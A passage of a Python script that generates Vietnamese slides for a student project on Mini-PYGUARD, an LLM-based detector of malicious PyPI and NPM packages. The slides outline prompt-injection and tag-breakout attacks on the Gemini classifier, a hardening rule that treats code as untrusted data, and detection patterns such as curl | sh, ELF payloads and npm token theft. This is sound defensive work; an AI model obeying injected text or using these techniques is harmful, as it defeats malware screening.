               "Kết hợp kho tri thức vector hai chỉ mục và suy luận ngữ cảnh để loại bỏ báo động giả", 8)

    add_card(s8, Inches(0.6), Inches(1.38), Inches(5.9), Inches(3.34),
             "Dual FAISS Vector Store (3072 chiều)",
             [
                 ("seq.index", "Mã hóa chuỗi hành vi đo độ tương đồng cấu trúc sim_s."),
                 ("code.index", "Mã hóa ngữ cảnh code đo độ tương đồng ngữ nghĩa sim_c."),
                 ("Truy xuất Top-K", "Tính 0.5·sim_s + 0.5·sim_c, lấy Top-K Sạch & Mã độc gần nhất."),
                 ("Bền bỉ & linh hoạt", "Dùng gemini-embedding-001 (3072d), có Local Hash Fallback."),
             ], ACCENT_BLUE, WHITE, 12.5, 3.5)

    add_card(s8, Inches(6.83), Inches(1.38), Inches(5.9), Inches(3.34),
             "Quy trình ra quyết định 2 nhánh",
             [
                 ("Nhánh nhanh", "Khớp malicious_only → MALICIOUS ngay; benign ngắn → BENIGN."),
                 ("Nhánh sâu (RAG)", "Kích hoạt cho mẫu Justifiable hoặc chuỗi hành vi mới."),
                 ("Đối chiếu đa nguồn", "Code + README.md + Distinction Rules + Top-K từ FAISS."),
                 ("Hiệu quả chứng minh", "2captcha_python → BENIGN (0 FP); paquete-malicioso → MALICIOUS."),
             ], ACCENT_GREEN, WHITE, 12.5, 3.5)

    # Editable diagram blocks (Slide 8)
    add_diag_box(s8, Inches(0.6), Inches(4.92), Inches(2.45), Inches(1.95),
                 "VÙNG XÁM", ["Justifiable hoặc", "Chuỗi hành vi mới", "(Seq + Code)"],
                 NAVY_DARK, WHITE, 13, 12)
    add_diag_arrow(s8, Inches(3.11), Inches(5.26), Inches(0.24), Inches(0.24), ACCENT_BLUE)
    add_diag_arrow(s8, Inches(3.11), Inches(6.28), Inches(0.24), Inches(0.24), ACCENT_BLUE)

    add_diag_box(s8, Inches(3.41), Inches(4.92), Inches(2.85), Inches(0.92),
                 "seq.index (3072d)", ["Đo tương đồng sim_s"], ACCENT_BLUE, SOFT_BLUE, 12.5, 11.5)
    add_diag_box(s8, Inches(3.41), Inches(5.95), Inches(2.85), Inches(0.92),
                 "code.index (3072d)", ["Đo ngữ cảnh sim_c"], ACCENT_BLUE, SOFT_BLUE, 12.5, 11.5)

    add_diag_arrow(s8, Inches(6.32), Inches(5.26), Inches(0.24), Inches(0.24), ACCENT_BLUE)
    add_diag_arrow(s8, Inches(6.32), Inches(6.28), Inches(0.24), Inches(0.24), ACCENT_BLUE)

    add_diag_box(s8, Inches(6.62), Inches(4.92), Inches(2.9), Inches(1.95),
                 "TRUY XUẤT TOP-K", ["0.5·sim_s + 0.5·sim_c", "Top-K Sạch & Mã độc", "+ README + Rules"],
                 ACCENT_AMBER, SOFT_AMBER, 13, 12)
    add_diag_arrow(s8, Inches(9.58), Inches(5.76), Inches(0.24), Inches(0.28), ACCENT_GREEN)
    add_diag_box(s8, Inches(9.88), Inches(4.92), Inches(2.85), Inches(1.95),
                 "GEMINI RAG", ["2captcha → BENIGN", "paquete → MALICIOUS", "0 False Positive"],
                 ACCENT_GREEN, SOFT_GREEN, 13, 12)

    # =========================================================================
    # SLIDE 9: 5 LIMITATIONS -> 5 EXTENSIONS OVERVIEW
    # =========================================================================
    s9 = prs.slides.add_slide(blank)
    set_bg(s9, BG_LIGHT)
    add_header(s9, "Từ hạn chế của bài báo gốc đến 5 lớp mở rộng",
               "Chủ động xây dựng 5 module vá trực tiếp các điểm yếu tác giả nêu ở Mục 4.3, 6.3, 6.6 & 7", 9)

    table_shape = s9.shapes.add_table(6, 4, Inches(0.55), Inches(1.5), Inches(12.23), Inches(5.15))
    tbl = table_shape.table
    col_widths = [Inches(0.9), Inches(3.7), Inches(3.93), Inches(3.7)]
    for i, w_ in enumerate(col_widths):
        tbl.columns[i].width = w_

    headers = ["STT", "Giới hạn của PYGUARD gốc", "Giải pháp mở rộng (Mini-PYGUARD)", "Module triển khai"]
    data = [
        ("Ext #1", "100% ca bỏ lọt (19 FN) do điểm mù ngoài code Python (Dep Confusion, Remote Git, Binary).", "Tầng Supply-Chain Audit quét metadata, phiên bản 99.x, URL lạ & Magic Bytes.", "src/supply_chain_auditor.py"),
        ("Ext #2", "Rủi ro tấn công Prompt Injection vào comment, docstring hoặc README.md.", "AST Code Sanitization gọt comment/docstring + lọc README + Prompt Hardening.", "src/code_sanitizer.py"),
        ("Ext #3", "Phân tích độc lập từng file → dễ bị qua mặt khi tách payload qua nhiều file.", "Dựng Cross-File Call Graph bằng AST, ghép chuỗi hành vi xuyên module.", "src/cross_file_analyzer.py"),
        ("Ext #4", "Mở rộng sang NPM phát sinh 14 FP do thiếu ngữ nghĩa về npm lifecycle hooks.", "Tách Ecosystem Adapter riêng phân loại prepare/postinstall & luật RAG NPM.", "src/ecosystem_adapter.py\nknowledge/adapters/npm_adapter.json"),
        ("Ext #5", "4.82% ảo giác khi LLM ánh xạ hành vi; kho FAISS & PrefixSpan cập nhật thủ công.", "AST Semantic Grounding chặn ảo giác + cờ --learn tự động nạp FAISS/PrefixSpan.", "src/grounding_validator.py\nsrc/continual_learner.py"),
    ]

    for c, h in enumerate(headers):
        cell = tbl.cell(0, c)
        cell.fill.solid()
        cell.fill.fore_color.rgb = NAVY_DARK
        cell.vertical_anchor = MSO_ANCHOR.MIDDLE
        p = cell.text_frame.paragraphs[0]
        p.text = h
        p.font.name = FONT_MAIN
        p.font.size = Pt(12.5)
        p.font.bold = True
        p.font.color.rgb = WHITE

    for r_idx, row in enumerate(data, start=1):
        bg = WHITE if r_idx % 2 == 1 else RGBColor(241, 245, 249)
        for c_idx, val in enumerate(row):
            cell = tbl.cell(r_idx, c_idx)
            cell.fill.solid()
            cell.fill.fore_color.rgb = bg
            cell.vertical_anchor = MSO_ANCHOR.MIDDLE
            p = cell.text_frame.paragraphs[0]
            p.text = val
            p.font.name = FONT_MAIN
            p.font.size = Pt(11.8)
            if c_idx == 0:
                p.font.bold = True
                p.font.color.rgb = ACCENT_BLUE
            elif c_idx == 3:
                p.font.name = "Consolas"
                p.font.size = Pt(10.8)
                p.font.color.rgb = ACCENT_GREEN
            else:
                p.font.color.rgb = SLATE_TEXT

    # =========================================================================
    # SLIDE 10: EXTENSIONS #1 & #2 (NATIVE EDITABLE BLOCKS)
    # =========================================================================
    s10 = prs.slides.add_slide(blank)
    set_bg(s10, BG_LIGHT)
    add_header(s10, "Mở rộng #1 & #2: Vá điểm mù & Kháng Prompt Injection",
               "Bảo vệ hệ thống trước mã độc ngoài Python và các đòn tấn công đối kháng trực tiếp vào LLM", 10)

    add_card(s10, Inches(0.6), Inches(1.38), Inches(5.9), Inches(3.34),
             "Ext #1: Supply-Chain Blind-Spot Audit",
             [
                 ("Dependency Confusion", "Phát hiện version 99.x & typosquatting (Levenshtein = 1)."),
                 ("Remote Repo Install", "Bắt khai báo kéo mã từ git+http://, URL lạ ngoài PyPI."),
                 ("Non-Python Payloads", "Quét .sh/.ps1 (curl | sh) & Magic Bytes (\\x7fELF, MZ)."),
                 ("Kết quả blindspot-demo", "Python sạch 100%, bắt trọn 5/5 lỗi HIGH → MALICIOUS."),
             ], ACCENT_RED, WHITE, 12.5, 3.5)

    add_card(s10, Inches(6.83), Inches(1.38), Inches(5.9), Inches(3.34),
             "Ext #2: AST Sanitization & Prompt Hardening",
             [
                 ("AST Sanitization", "Xóa sạch # comments, docstrings & chuỗi chết bằng AST."),
                 ("Chặn Tag Breakout", "Che thẻ </source_code>, <system> & lọc tiêm lệnh README."),
                 ("Prompt Hardening", "Luật bậc 0 ép Gemini xem mã nguồn là UNTRUSTED DATA."),
                 ("Kết quả prompt-inject", "Gọt sạch 8/8 nỗ lực tiêm lệnh → vẫn bắt MALICIOUS."),
             ], ACCENT_AMBER, WHITE, 12.5, 3.5)

    # Left panel: Ext #1 flow
    add_diag_panel(s10, Inches(0.6), Inches(4.88), Inches(5.9), Inches(2.0), ACCENT_RED)
    add_diag_box(s10, Inches(0.74), Inches(5.05), Inches(1.75), Inches(1.66),
                 "blindspot-demo", ["Python sạch 100%", "ver 99.x | .sh", "ELF .dat"], NAVY_DARK, BG_LIGHT, 12, 11)
    add_diag_arrow(s10, Inches(2.53), Inches(5.76), Inches(0.2), Inches(0.24), ACCENT_RED)
    add_diag_box(s10, Inches(2.77), Inches(5.05), Inches(1.88), Inches(1.66),
                 "Stage 0 Audit", ["Dep Confusion", "git+http & curl|sh", "Magic \\x7fELF"], ACCENT_RED, SOFT_RED, 12, 11)
    add_diag_arrow(s10, Inches(4.69), Inches(5.76), Inches(0.2), Inches(0.24), ACCENT_RED)
    add_diag_box(s10, Inches(4.93), Inches(5.05), Inches(1.43), Inches(1.66),
                 "5/5 HIGH", ["Phán quyết:", "MALICIOUS"], ACCENT_RED, WHITE, 12, 11.5)

    # Right panel: Ext #2 flow
    add_diag_panel(s10, Inches(6.83), Inches(4.88), Inches(5.9), Inches(2.0), ACCENT_AMBER)
    add_diag_box(s10, Inches(6.97), Inches(5.05), Inches(1.75), Inches(1.66),
                 "prompt-inject", ["README: 2 dòng", "setup.py: 6 vị trí", "</source_code>"], NAVY_DARK, BG_LIGHT, 12, 11)
    add_diag_arrow(s10, Inches(8.76), Inches(5.76), Inches(0.2), Inches(0.24), ACCENT_AMBER)
    add_diag_box(s10, Inches(9.0), Inches(5.05), Inches(1.88), Inches(1.66),
                 "AST Sanitizer", ["Xóa comment", "Xóa docstring", "Lọc thẻ phá khung"], ACCENT_AMBER, SOFT_AMBER, 12, 11)
    add_diag_arrow(s10, Inches(10.92), Inches(5.76), Inches(0.2), Inches(0.24), ACCENT_AMBER)
    add_diag_box(s10, Inches(11.16), Inches(5.05), Inches(1.43), Inches(1.66),
                 "GỌT 8/8", ["RAG bắt trọn:", "MALICIOUS"], ACCENT_RED, WHITE, 12, 11.5)

    # =========================================================================
    # SLIDE 11: EXTENSIONS #3 & #4 (NATIVE EDITABLE BLOCKS)
    # =========================================================================
    s11 = prs.slides.add_slide(blank)
    set_bg(s11, BG_LIGHT)
    add_header(s11, "Mở rộng #3 & #4: Phân tích xuyên file & Ecosystem Adapter",
               "Đánh bại kỹ thuật chia nhỏ payload (Split-Payload) và giảm báo động giả trên hệ sinh thái NPM", 11)

    add_card(s11, Inches(0.6), Inches(1.38), Inches(5.9), Inches(3.34),
             "Ext #3: Cross-File Inter-Procedural Analysis",
             [
                 ("Kịch bản né tránh", "Tách payload ra 4 file (collector, transformer, exfil, setup)."),
                 ("Cross-File Call Graph", "Truy vết từ entrypoint, duyệt post-order giữ đúng thứ tự."),
                 ("Tiết kiệm chi phí", "Tái sử dụng triple đã ánh xạ ở Stage 2, không gọi lại LLM."),
                 ("Kết quả split-payload", "4 file lẻ BENIGN → ghép chuỗi 3 hành vi → MALICIOUS."),
             ], ACCENT_BLUE, WHITE, 12.5, 3.5)

    add_card(s11, Inches(6.83), Inches(1.38), Inches(5.9), Inches(3.34),
             "Ext #4: Ecosystem-Specific Adapter (NPM)",
             [
                 ("Kiến trúc tách lớp", "Tách Core Knowledge khỏi npm_adapter.json đặc thù JS."),
                 ("Phân loại Hooks", "Nhận diện husky, node-gyp, tsc là BENIGN_BUILD_HOOK."),
                 ("Luật RAG đặc thù", "Phân biệt NODE_ENV/package.json với NPM_TOKEN/.npmrc."),
                 ("Đối chứng NPM", "build-demo → BENIGN (0 FP); mal-demo → MALICIOUS."),
             ], ACCENT_GREEN, WHITE, 12.5, 3.5)

    # Left panel: Ext #3 flow
    add_diag_panel(s11, Inches(0.6), Inches(4.88), Inches(5.9), Inches(2.0), ACCENT_BLUE)
    add_diag_box(s11, Inches(0.74), Inches(5.05), Inches(1.38), Inches(1.66),
                 "setup.py", ["Entrypoint", "(0 API lẻ)"], NAVY_DARK, BG_LIGHT, 12, 11)
    add_diag_arrow(s11, Inches(2.16), Inches(5.76), Inches(0.2), Inches(0.24), ACCENT_BLUE)
    add_diag_box(s11, Inches(2.4), Inches(5.05), Inches(2.25), Inches(1.66),
                 "Call Graph (3 File)", ["1. collector → get_env", "2. transform → encode", "3. exfil → http_post"],
                 ACCENT_BLUE, SOFT_BLUE, 12, 11)
    add_diag_arrow(s11, Inches(4.69), Inches(5.76), Inches(0.2), Inches(0.24), ACCENT_RED)
    add_diag_box(s11, Inches(4.93), Inches(5.05), Inches(1.43), Inches(1.66),
                 "GHÉP CHUỖI", ["4 file BENIGN", "→ MALICIOUS"], ACCENT_RED, SOFT_RED, 12, 11)

    # Right panel: Ext #4 flow
    add_diag_panel(s11, Inches(6.83), Inches(4.88), Inches(5.9), Inches(2.0), ACCENT_GREEN)
    add_diag_box(s11, Inches(6.97), Inches(5.05), Inches(1.68), Inches(1.66),
                 "package.json", ["prepare: husky", "postinstall: node"], NAVY_DARK, BG_LIGHT, 12, 11)
    add_diag_arrow(s11, Inches(8.69), Inches(5.76), Inches(0.2), Inches(0.24), ACCENT_GREEN)
    add_diag_box(s11, Inches(8.93), Inches(5.05), Inches(1.92), Inches(1.66),
                 "NPM Adapter", ["husky → BENIGN", "node → Quét JS", "+ 3 Luật NPM"], ACCENT_GREEN, SOFT_GREEN, 12, 11)
    add_diag_arrow(s11, Inches(10.89), Inches(5.76), Inches(0.2), Inches(0.24), ACCENT_GREEN)
    add_diag_box(s11, Inches(11.13), Inches(5.05), Inches(1.46), Inches(1.66),
                 "KẾT QUẢ", ["build: BENIGN", "mal: MALICIOUS"], ACCENT_BLUE, WHITE, 12, 11)

    # =========================================================================
    # SLIDE 12: EXTENSION #5 (NATIVE EDITABLE BLOCKS)
    # =========================================================================
    s12 = prs.slides.add_slide(blank)
    set_bg(s12, BG_LIGHT)
    add_header(s12, "Mở rộng #5: AST Semantic Grounding & Continual Learning",
               "Kiểm soát ảo giác của mô hình ngôn ngữ và khép kín vòng đời cập nhật tri thức tự động", 12)

    add_card(s12, Inches(0.6), Inches(1.38), Inches(5.9), Inches(3.34),
             "Ext #5A: AST Semantic Grounding",
             [
                 ("Vấn đề 4.82% ảo giác", "LLM có thể bịa hành vi hoặc gán nhầm nhóm ngữ nghĩa."),
                 ("Ràng buộc 2 lớp", "Ép khớp taxonomy.json và họ API thực tế trên cây AST."),
                 ("Tự động hiệu chỉnh", "Ghi log [GROUNDING] và sửa về hành vi chuẩn an toàn."),
                 ("Kiểm thử thực tế", "Chặn và sửa đúng ca giả lập os.getenv → get_env_var."),
             ], ACCENT_BLUE, WHITE, 12.5, 3.5)

    add_card(s12, Inches(6.83), Inches(1.38), Inches(5.9), Inches(3.34),
             "Ext #5B: Vòng lặp Tự học (--learn)",
             [
                 ("1 lệnh duy nhất", "python -m src.main --learn output/<report>.json."),
                 ("Chống trùng lặp", "Lưu cả chuỗi đơn file & Cross-File vào learned_cases.json."),
                 ("Tự tái huấn luyện", "Tự xây lại Dual FAISS (3072d) & chạy lại PrefixSpan."),
                 ("Kết quả thực nghiệm", "FAISS tăng 13 → 18 ca; PrefixSpan đạt 6 P_opt (100%)."),
             ], ACCENT_GREEN, WHITE, 12.5, 3.5)

    # Left panel: Ext #5A flow
    add_diag_panel(s12, Inches(0.6), Inches(4.88), Inches(5.9), Inches(2.0), ACCENT_BLUE)
    add_diag_box(s12, Inches(0.74), Inches(5.05), Inches(1.68), Inches(1.66),
                 "AST + LLM", ["API: os.getenv", "Bịa: exec_shell"], ACCENT_RED, SOFT_RED, 12, 11)
    add_diag_arrow(s12, Inches(2.46), Inches(5.76), Inches(0.2), Inches(0.24), ACCENT_BLUE)
    add_diag_box(s12, Inches(2.7), Inches(5.05), Inches(1.95), Inches(1.66),
                 "AST Grounding", ["Check taxonomy", "Check họ AST", "Phát hiện lỗi!"], ACCENT_BLUE, SOFT_BLUE, 12, 11)
    add_diag_arrow(s12, Inches(4.69), Inches(5.76), Inches(0.2), Inches(0.24), ACCENT_GREEN)
    add_diag_box(s12, Inches(4.93), Inches(5.05), Inches(1.43), Inches(1.66),
                 "HIỆU CHỈNH", ["Tự sửa về:", "get_env_var"], ACCENT_GREEN, SOFT_GREEN, 12, 11.5)

    # Right panel: Ext #5B flow
    add_diag_panel(s12, Inches(6.83), Inches(4.88), Inches(5.9), Inches(2.0), ACCENT_GREEN)
    add_diag_box(s12, Inches(6.97), Inches(5.05), Inches(1.68), Inches(1.66),
                 "--learn JSON", ["paquete-mal...", "split-payload"], NAVY_DARK, BG_LIGHT, 12, 11)
    add_diag_arrow(s12, Inches(8.69), Inches(5.76), Inches(0.2), Inches(0.24), ACCENT_GREEN)
    add_diag_box(s12, Inches(8.93), Inches(5.05), Inches(1.92), Inches(1.66),
                 "learned_cases", ["Chống trùng lặp", "Rebuild FAISS", "Re-mine Prefix"], ACCENT_AMBER, SOFT_AMBER, 12, 11)
    add_diag_arrow(s12, Inches(10.89), Inches(5.76), Inches(0.2), Inches(0.24), ACCENT_GREEN)
    add_diag_box(s12, Inches(11.13), Inches(5.05), Inches(1.46), Inches(1.66),
                 "TRI THỨC", ["FAISS: 13→18", "P_opt: 6 (100%)"], ACCENT_GREEN, SOFT_GREEN, 12, 11)

    # =========================================================================
    # SLIDE 13: EXPERIMENTAL RESULTS
    # =========================================================================
    s13 = prs.slides.add_slide(blank)
    set_bg(s13, BG_LIGHT)
    add_header(s13, "Kết quả thực nghiệm tổng hợp",
               "Đánh giá trên 13 mẫu đơn lẻ chuẩn và 7 gói cấp Package (PyPI & NPM thực tế + đối chứng)", 13)

    kpis = [
        ("13 / 13", "Mẫu đơn lẻ (100% Acc)", ACCENT_BLUE),
        ("7 / 7", "Gói PyPI & NPM (0 FP / 0 FN)", ACCENT_GREEN),
        ("3072-d", "Dual FAISS (18 ca sau --learn)", ACCENT_BLUE),
        ("5 / 5", "Extension vượt bài báo gốc", ACCENT_AMBER),
    ]
    kx = Inches(0.6)
    for val, lbl, col in kpis:
        add_badge(s13, kx, Inches(1.42), Inches(2.82), Inches(0.95), f"{val}\n{lbl}", col, WHITE, 13)
        kx += Inches(3.1)

    t_res = s13.shapes.add_table(8, 4, Inches(0.6), Inches(2.58), Inches(12.13), Inches(4.2)).table
    cw = [Inches(3.1), Inches(1.3), Inches(1.7), Inches(6.03)]
    for i, w_ in enumerate(cw):
        t_res.columns[i].width = w_

    r_headers = ["Gói kiểm thử (Package)", "Hệ sinh thái", "Phán quyết", "Điểm nổi bật được chứng minh"]
    r_rows = [
        ("2captcha_python-1.5.1 (Thật)", "PyPI", "BENIGN", "Lọc báo động giả (0 FP) trên thư viện HTTP thật nhờ FAISS + README."),
        ("paquete-malicioso-99.99.99 (Thật)", "PyPI", "MALICIOUS", "Bắt chuỗi hành vi mới (8 actions) trên setup.py nhờ FAISS + RAG."),
        ("npm-malicious-demo", "NPM", "MALICIOUS", "Áp dụng chéo tri thức PyPI → NPM (RQ5) bắt postinstall đánh cắp token."),
        ("npm-benign-build-demo", "NPM", "BENIGN", "Ext #4: NPM Adapter nhận diện husky & postinstall build hợp lệ (0 FP)."),
        ("blindspot-demo-pkg", "PyPI", "MALICIOUS", "Ext #1: Code Python sạch 100%, bắt 5/5 lỗi HIGH (Dep Confusion, ELF, sh)."),
        ("prompt-injection-demo", "PyPI", "MALICIOUS", "Ext #2: Gọt sạch 8/8 câu lệnh Prompt Injection trong README & setup.py."),
        ("split-payload-demo", "PyPI", "MALICIOUS", "Ext #3: 4 file lẻ đều BENIGN → Cross-File Call Graph ghép chuỗi bắt trọn."),
    ]

    for c, h in enumerate(r_headers):
        cell = t_res.cell(0, c)
        cell.fill.solid()
        cell.fill.fore_color.rgb = NAVY_DARK
        cell.vertical_anchor = MSO_ANCHOR.MIDDLE
        p = cell.text_frame.paragraphs[0]
        p.text = h
        p.font.name = FONT_MAIN
        p.font.size = Pt(12)
        p.font.bold = True
        p.font.color.rgb = WHITE

    for r_idx, row in enumerate(r_rows, start=1):
        bg = WHITE if r_idx % 2 == 1 else RGBColor(241, 245, 249)
        for c_idx, val in enumerate(row):
            cell = t_res.cell(r_idx, c_idx)
            cell.fill.solid()
            cell.fill.fore_color.rgb = bg
            cell.vertical_anchor = MSO_ANCHOR.MIDDLE
            p = cell.text_frame.paragraphs[0]
            p.text = val
            p.font.name = FONT_MAIN
            p.font.size = Pt(11.8)
            if c_idx == 2:
                p.font.bold = True
                p.font.color.rgb = ACCENT_RED if val == "MALICIOUS" else ACCENT_GREEN
            elif c_idx == 0:
                p.font.bold = True
                p.font.color.rgb = NAVY_DARK
            else:
                p.font.color.rgb = SLATE_TEXT

    # =========================================================================
    # SLIDE 14: LIVE DEMO SCRIPT
    # =========================================================================
    s14 = prs.slides.add_slide(blank)
    set_bg(s14, BG_LIGHT)
    add_header(s14, "Kịch bản Demo trực tiếp",
               "4 lệnh CLI minh họa trực quan toàn bộ năng lực từ lõi PYGUARD đến 5 lớp mở rộng", 14)

    demos = [
        ("1. Quét gói PyPI thực tế (Benign vs. Malware)",
         "python -m src.main --package real_packages/2captcha_python-1.5.1\npython -m src.main --package real_packages/paquete-malicioso-99.99.99",
         "Chứng minh 0 False Positive trên thư viện thật và bắt malware mới qua Dual FAISS + RAG."),
        ("2. Vá điểm mù & Chống Prompt Injection (Ext #1 & #2)",
         "python -m src.main --package real_packages/blindspot-demo-pkg\npython -m src.main --package real_packages/prompt-injection-demo",
         "Bắt Dependency Confusion/ELF ngụy trang và gọt sạch 8/8 nỗ lực tiêm lệnh vào LLM."),
        ("3. Chống tách payload & Quét NPM Adapter (Ext #3 & #4)",
         "python -m src.main --package real_packages/split-payload-demo\npython -m src.main --package real_packages/npm-benign-build-demo --ecosystem npm",
         "Ghép luồng xuyên 4 file Python và phân biệt chuẩn postinstall sạch trên hệ sinh thái NPM."),
        ("4. Vòng lặp Tự học Continual Learning (Ext #5)",
         "python -m src.main --learn output/paquete-malicioso-99.99.99_analysis_result.json",
         "Tự động nạp ca mới vào kho tri thức, xây lại Dual FAISS (3072d) và re-mine PrefixSpan."),
    ]

    dy = Inches(1.48)
    for title, cmd, note in demos:
        card = s14.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, Inches(0.6), dy, Inches(12.13), Inches(1.22))
        card.adjustments[0] = 0.08
        card.fill.solid()
        card.fill.fore_color.rgb = WHITE
        card.line.color.rgb = CARD_BORDER

        ttb = s14.shapes.add_textbox(Inches(0.82), dy + Inches(0.08), Inches(5.3), Inches(0.35))
        tp = ttb.text_frame.paragraphs[0]
        tp.text = title
        tp.font.name = FONT_MAIN
        tp.font.size = Pt(13.5)
        tp.font.bold = True
        tp.font.color.rgb = ACCENT_BLUE

        ntb = s14.shapes.add_textbox(Inches(0.82), dy + Inches(0.45), Inches(5.3), Inches(0.68))
        ntb.text_frame.word_wrap = True
        np_ = ntb.text_frame.paragraphs[0]
        np_.text = note
        np_.font.name = FONT_MAIN
        np_.font.size = Pt(11.8)
        np_.font.color.rgb = SLATE_TEXT

        term = s14.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, Inches(6.25), dy + Inches(0.14), Inches(6.28), Inches(0.94))
        term.adjustments[0] = 0.08
        term.fill.solid()
        term.fill.fore_color.rgb = NAVY_DARK
        term.line.fill.background()

        ctb = s14.shapes.add_textbox(Inches(6.42), dy + Inches(0.22), Inches(5.95), Inches(0.8))
        ctb.text_frame.word_wrap = True
        cp = ctb.text_frame.paragraphs[0]
        cp.text = cmd
        cp.font.name = "Consolas"
        cp.font.size = Pt(10.5)
        cp.font.color.rgb = ACCENT_CYAN

        dy += Inches(1.36)

    # =========================================================================
    # SLIDE 15: CONCLUSION & Q&A
    # =========================================================================
    s15 = prs.slides.add_slide(blank)
    set_bg(s15, NAVY_DARK)

    strip15 = s15.shapes.add_shape(MSO_SHAPE.RECTANGLE, Inches(0), Inches(0), Inches(0.22), Inches(7.5))
    strip15.fill.solid()
    strip15.fill.fore_color.rgb = ACCENT_CYAN
    strip15.line.fill.background()

    h15 = s15.shapes.add_textbox(Inches(0.9), Inches(0.85), Inches(11.5), Inches(0.8))
    hp = h15.text_frame.paragraphs[0]
    hp.text = "Kết luận & Thảo luận (Q&A)"
    hp.font.name = FONT_MAIN
    hp.font.size = Pt(36)
    hp.font.bold = True
    hp.font.color.rgb = WHITE

    summary_points = [
        ("Tái lập trọn vẹn lõi PYGUARD", "AST Alias Extractor, bộ ba (Action, Object, Intention), PrefixSpan Algorithm 1 và Dual FAISS 3072 chiều + RAG."),
        ("Vượt trội với 5 lớp phòng thủ mở rộng", "Vá toàn bộ 5 điểm yếu bài báo gốc: Điểm mù Supply-Chain, Prompt Injection, Split-Payload xuyên file, NPM Adapter và Tự học --learn."),
        ("Sẵn sàng ứng dụng thực tế", "Đạt 100% độ chính xác (0 FP / 0 FN) trên 13 mẫu chuẩn và 7 gói PyPI/NPM; mã nguồn công khai trên GitHub."),
    ]

    cy = Inches(2.0)
    for head, desc in summary_points:
        box = s15.shapes.add_shape(MSO_SHAPE.ROUNDED_RECTANGLE, Inches(0.9), cy, Inches(11.5), Inches(1.05))
        box.adjustments[0] = 0.08
        box.fill.solid()
        box.fill.fore_color.rgb = RGBColor(30, 41, 59)
        box.line.color.rgb = RGBColor(51, 65, 85)

        tb = s15.shapes.add_textbox(Inches(1.15), cy + Inches(0.14), Inches(11.0), Inches(0.8))
        tb.text_frame.word_wrap = True
        p = tb.text_frame.paragraphs[0]
        r1 = p.add_run()
        r1.text = f"✓  {head}: "
        r1.font.name = FONT_MAIN
        r1.font.size = Pt(15)
        r1.font.bold = True
        r1.font.color.rgb = ACCENT_CYAN
        r2 = p.add_run()
        r2.text = desc
        r2.font.name = FONT_MAIN
        r2.font.size = Pt(14)
        r2.font.color.rgb = WHITE
        cy += Inches(1.22)

    thanks = s15.shapes.add_textbox(Inches(0.9), Inches(5.85), Inches(11.5), Inches(1.1))
    thanks.text_frame.word_wrap = True
    tp1 = thanks.text_frame.paragraphs[0]
    tp1.text = "Cảm ơn Thầy Nghi Hoàng Khoa và các bạn đã lắng nghe!"
    tp1.alignment = PP_ALIGN.CENTER
    tp1.font.name = FONT_MAIN
    tp1.font.size = Pt(20)
    tp1.font.bold = True
    tp1.font.color.rgb = WHITE

    tp2 = thanks.text_frame.add_paragraph()
    tp2.space_before = Pt(6)
    tp2.text = "24521661 Lương Hoàng Thiện  •  24520484 Nguyễn Tuấn Hiệp  •  github.com/lht8787/mini-pyguard"
    tp2.alignment = PP_ALIGN.CENTER
    tp2.font.name = FONT_MAIN
    tp2.font.size = Pt(13)
    tp2.font.color.rgb = RGBColor(148, 163, 184)

    out_path = "Mini_PYGUARD_Presentation.pptx"
    prs.save(out_path)
    print(f"[SUCCESS] Generated {out_path} ({TOTAL_SLIDES} slides, 100% native editable shapes)")


if __name__ == "__main__":
    build_presentation()